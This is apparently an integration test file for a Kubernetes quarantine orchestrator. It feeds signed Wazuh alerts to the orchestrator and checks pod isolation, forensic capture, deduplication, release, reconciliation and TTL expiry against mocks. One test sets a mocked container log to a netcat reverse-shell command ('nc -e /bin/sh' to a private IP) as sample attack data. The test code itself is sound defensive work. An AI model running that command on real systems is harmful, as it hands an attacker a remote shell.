// SPDX-License-Identifier: Apache-2.0
#![allow(clippy::disallowed_methods)]

mod common;

use common::mock_k8s::{MockK8sClient, sample_pod};
use jiff::{SignedDuration, Timestamp};
use k8s_openapi::{
    api::networking::v1::NetworkPolicy, apimachinery::pkg::apis::meta::v1::ObjectMeta,
};
use kube_quarantine::{
    domain::{
        action::RemediationAction,
        ids::{IncidentId, NamespaceName, PodName},
        incident::IncidentStatus,
    },
    k8s::{
        client::K8sClient,
        isolator::{LABEL_INCIDENT_ID, LABEL_MANAGED_BY, LABEL_STATUS, MANAGED_BY_VALUE},
    },
    orchestrator::{
        OrchestratorConfig, OrchestratorDeps, QuarantineNotification, QuarantineOrchestrator,
    },
    policy::{guards::IsolationCircuitBreaker, loader::PlaybookStore},
    store::{models::IncidentFilter, repository::IncidentRepository, sqlite::SqliteIncidentStore},
    wazuh::{extractor::DEFAULT_POD_CIDRS, signature::HmacVerifier},
    worker::{reconciler::reconcile_once, ttl_reaper::reap_expired_once},
};
use std::{collections::BTreeMap, error::Error, sync::Arc};
use tokio::sync::mpsc;

const TEST_PLAYBOOK_YAML: &str = r#"
rules:
  - name: prod-reverse-shell-forensics
    priority: 100
    match:
      min_level: 14
      namespaces:
        - prod
      pod_labels:
        forensics: enabled
    action:
      type: forensic_snapshot_and_isolate
      ttl_seconds: 1800
      forensic_tail_lines: 200
  - name: unsafe-evict-test
    priority: 200
    match:
      rule_ids:
        - "100999"
    action:
      type: terminate_and_rollout
"#;

type TestOrchestrator = QuarantineOrchestrator<SqliteIncidentStore, MockK8sClient>;

async fn setup_harness() -> Result<
    (
        Arc<SqliteIncidentStore>,
        Arc<MockK8sClient>,
        Arc<HmacVerifier>,
        TestOrchestrator,
        mpsc::Receiver<QuarantineNotification>,
    ),
    Box<dyn Error>,
> {
    let store = Arc::new(SqliteIncidentStore::connect("sqlite::memory:", 1).await?);
    let k8s = Arc::new(MockK8sClient::new());
    let playbooks = Arc::new(PlaybookStore::from_yaml_str(TEST_PLAYBOOK_YAML)?);
    let cb = Arc::new(IsolationCircuitBreaker::new());
    let verifier = Arc::new(HmacVerifier::new(b"test-webhook-secret", None)?);
    let (tx, rx) = mpsc::channel(16);

    let deps = OrchestratorDeps {
        store: Arc::clone(&store),
        k8s: Arc::clone(&k8s),
        playbooks,
        circuit_breaker: cb,
        verifier: Arc::clone(&verifier),
    };
    let config = OrchestratorConfig {
        dedup_window: SignedDuration::from_mins(5),
        default_forensic_tail_lines: 500,
        collector_egress: None,
        pod_cidrs: DEFAULT_POD_CIDRS.to_vec(),
        max_concurrent_k8s_ops: 4,
        global_dry_run: false,
    };
    let orch = QuarantineOrchestrator::new(deps, config, Some(tx));
    Ok((store, k8s, verifier, orch, rx))
}

fn forensic_pod(
    ns: &str,
    name: &str,
    uid: &str,
    ip: &str,
    cid: &str,
) -> k8s_openapi::api::core::v1::Pod {
    let mut pod = sample_pod(ns, name, uid, ip, cid, None);
    if let Some(ref mut labels) = pod.metadata.labels {
        labels.insert("forensics".to_owned(), "enabled".to_owned());
    }
    pod
}

fn wazuh_alert_json(alert_id: &str, rule_id: &str, level: u8, pod: &str, ts: &str) -> Vec<u8> {
    format!(
        r#"{{
            "id": "{alert_id}",
            "timestamp": "{ts}",
            "rule": {{ "id": "{rule_id}", "level": {level}, "description": "Reverse shell detected" }},
            "agent": {{ "id": "001", "name": "{pod}", "ip": "10.244.1.10" }},
            "data": {{ "kubernetes": {{ "namespace_name": "prod", "pod_name": "{pod}" }} }}
        }}"#
    )
    .into_bytes()
}

#[tokio::test]
async fn ingests_alert_captures_forensics_and_isolates_pod() -> Result<(), Box<dyn Error>> {
    let (store, k8s, verifier, orch, mut rx) = setup_harness().await?;
    k8s.insert_pod(forensic_pod(
        "prod",
        "api-7d9f-abcde",
        "uid-api-1",
        "10.244.1.10",
        "containerd://aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
    ));
    k8s.set_container_log(
        "prod",
        "api-7d9f-abcde",
        "app",
        "nc -e /bin/sh 10.0.0.9 4444",
    );

    let t0 = Timestamp::from_second(1_700_000_000)?;
    let p1 = wazuh_alert_json(
        "evt-1",
        "100042",
        14,
        "api-7d9f-abcde",
        "2023-11-14T22:13:20Z",
    );
    let sig1 = verifier.sign(&p1);
    let out1 = orch.ingest_wazuh_alert(&p1, Some(&sig1), t0).await?;

    assert!(!out1.deduplicated);
    assert_eq!(out1.incident.status, IncidentStatus::Isolated);
    assert_eq!(
        out1.incident.action,
        RemediationAction::ForensicSnapshotAndIsolate
    );
    assert_eq!(k8s.network_policy_count(), 1);
    assert_eq!(
        store
            .list_forensic_snapshots(&out1.incident.id)
            .await?
            .len(),
        1
    );
    assert_eq!(
        rx.recv().await.map(|n| n.event_type).as_deref(),
        Some("incident_remediated")
    );
    Ok(())
}

#[tokio::test]
async fn deduplicates_repeated_alerts_within_window() -> Result<(), Box<dyn Error>> {
    let (_store, k8s, verifier, orch, _rx) = setup_harness().await?;
    k8s.insert_pod(forensic_pod(
        "prod",
        "api-dedup-abcde",
        "uid-api-dedup",
        "10.244.1.12",
        "containerd://abababababababababababababababab",
    ));

    let t0 = Timestamp::from_second(1_700_000_000)?;
    let p1 = wazuh_alert_json(
        "evt-1",
        "100042",
        14,
        "api-dedup-abcde",
        "2023-11-14T22:13:20Z",
    );
    let out1 = orch
        .ingest_wazuh_alert(&p1, Some(&verifier.sign(&p1)), t0)
        .await?;

    let p2 = wazuh_alert_json(
        "evt-2",
        "100042",
        15,
        "api-dedup-abcde",
        "2023-11-14T22:14:00Z",
    );
    let out2 = orch
        .ingest_wazuh_alert(
            &p2,
            Some(&verifier.sign(&p2)),
            t0 + SignedDuration::from_secs(40),
        )
        .await?;

    assert!(out2.deduplicated);
    assert_eq!(out2.incident.id, out1.incident.id);
    assert_eq!(out2.incident.occurrence_count, 2);
    assert_eq!(k8s.network_policy_count(), 1);
    Ok(())
}

#[tokio::test]
async fn releases_quarantined_pod_manually_and_removes_policy() -> Result<(), Box<dyn Error>> {
    let (_store, k8s, verifier, orch, _rx) = setup_harness().await?;
    k8s.insert_pod(forensic_pod(
        "prod",
        "api-rel-abcde",
        "uid-api-2",
        "10.244.1.11",
        "containerd://dddddddddddddddddddddddddddddddd",
    ));

    let t0 = Timestamp::from_second(1_700_000_000)?;
    let p1 = wazuh_alert_json(
        "evt-rel",
        "100042",
        14,
        "api-rel-abcde",
        "2023-11-14T22:13:20Z",
    );
    let sig1 = verifier.sign(&p1);
    let out = orch.ingest_wazuh_alert(&p1, Some(&sig1), t0).await?;
    assert_eq!(k8s.network_policy_count(), 1);

    let released = orch
        .release_incident(
            &out.incident.id,
            "soc-lead",
            "false positive confirmed",
            t0 + SignedDuration::from_mins(2),
        )
        .await?;
    assert_eq!(released.status, IncidentStatus::Released);
    assert_eq!(k8s.network_policy_count(), 0);
    Ok(())
}

#[tokio::test]
async fn rolls_back_incident_to_failed_when_eviction_guard_rejects() -> Result<(), Box<dyn Error>> {
    let (store, k8s, verifier, orch, _rx) = setup_harness().await?;
    k8s.insert_pod(sample_pod(
        "evict-ns",
        "evict-pod-1",
        "uid-evict-1",
        "10.244.9.20",
        "containerd://bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb",
        Some(("ReplicaSet", "evict-rs", "rs-evict-1")),
    ));
    k8s.reject_eviction("evict-ns", "evict-pod-1", "disruption budget violated");

    let t0 = Timestamp::from_second(1_700_000_000)?;
    let payload = r#"{
        "id": "evt-fail-1",
        "timestamp": "2023-11-14T22:13:20Z",
        "rule": { "id": "100999", "level": 15, "description": "Critical exploit" },
        "agent": { "id": "009", "name": "evict-pod-1", "ip": "10.244.9.20" },
        "data": { "kubernetes": { "namespace_name": "evict-ns", "pod_name": "evict-pod-1" } }
    }"#
    .as_bytes()
    .to_vec();
    let sig = verifier.sign(&payload);
    let res = orch.ingest_wazuh_alert(&payload, Some(&sig), t0).await;
    assert!(res.is_err(), "ingestion must surface the eviction failure");

    let (all, total) = store.list_incidents(&IncidentFilter::default()).await?;
    assert_eq!(total, 1);
    assert_eq!(all[0].status, IncidentStatus::Failed);
    assert!(
        all[0]
            .failure_reason
            .as_deref()
            .is_some_and(|r| !r.trim().is_empty())
    );
    assert_eq!(k8s.network_policy_count(), 0);
    assert!(
        k8s.evicted_pods().is_empty(),
        "no pod should be evicted when guard rejects"
    );
    Ok(())
}

#[tokio::test]
async fn repairs_drifted_and_orphan_network_policies_via_reconciler() -> Result<(), Box<dyn Error>>
{
    let (store, k8s, verifier, orch, _rx) = setup_harness().await?;
    let ns = NamespaceName::new("prod")?;
    k8s.insert_pod(forensic_pod(
        "prod",
        "web-rec-0",
        "uid-web-rec",
        "10.244.1.30",
        "containerd://cccccccccccccccccccccccccccccccc",
    ));

    let t0 = Timestamp::from_second(1_700_000_000)?;
    let payload = wazuh_alert_json("evt-rec", "100042", 14, "web-rec-0", "2023-11-14T22:13:20Z");
    let sig = verifier.sign(&payload);
    let out = orch.ingest_wazuh_alert(&payload, Some(&sig), t0).await?;
    let np_name = out
        .incident
        .network_policy_name
        .clone()
        .ok_or("missing np")?;

    assert!(k8s.delete_network_policy(&ns, &np_name).await?);
    let orphan_np = NetworkPolicy {
        metadata: ObjectMeta {
            name: Some("kq-orphan".to_owned()),
            namespace: Some("prod".to_owned()),
            labels: Some(BTreeMap::from([
                (LABEL_MANAGED_BY.to_owned(), MANAGED_BY_VALUE.to_owned()),
                (LABEL_INCIDENT_ID.to_owned(), IncidentId::new().to_string()),
            ])),
            ..ObjectMeta::default()
        },
        spec: None,
    };
    k8s.apply_network_policy(&ns, "kq-orphan", &orphan_np)
        .await?;

    let reconcile_report = reconcile_once(store.as_ref(), k8s.as_ref(), None, t0).await;
    assert_eq!(reconcile_report.drift_repaired, 1);
    assert_eq!(k8s.network_policy_count(), 1);
    Ok(())
}

#[tokio::test]
async fn expires_isolated_incident_when_ttl_elapses() -> Result<(), Box<dyn Error>> {
    let (store, k8s, verifier, orch, _rx) = setup_harness().await?;
    let ns = NamespaceName::new("prod")?;
    let pod = PodName::new("web-ttl-0")?;
    k8s.insert_pod(forensic_pod(
        "prod",
        "web-ttl-0",
        "uid-web-ttl",
        "10.244.1.31",
        "containerd://eeeeeeeeeeeeeeeeeeeeeeeeeeeeeeee",
    ));

    let t0 = Timestamp::from_second(1_700_000_000)?;
    let payload = wazuh_alert_json("evt-ttl", "100042", 14, "web-ttl-0", "2023-11-14T22:13:20Z");
    let sig = verifier.sign(&payload);
    let _out = orch.ingest_wazuh_alert(&payload, Some(&sig), t0).await?;
    assert_eq!(k8s.network_policy_count(), 1);

    let reap_report =
        reap_expired_once(store.as_ref(), &orch, t0 + SignedDuration::from_secs(1805)).await;
    assert_eq!(reap_report.expired, 1);
    assert_eq!(k8s.network_policy_count(), 0);
    let pod_after = k8s.get_pod(&ns, &pod).await?.ok_or("pod missing")?;
    assert!(
        !pod_after
            .metadata
            .labels
            .unwrap_or_default()
            .contains_key(LABEL_STATUS)
    );
    Ok(())
}
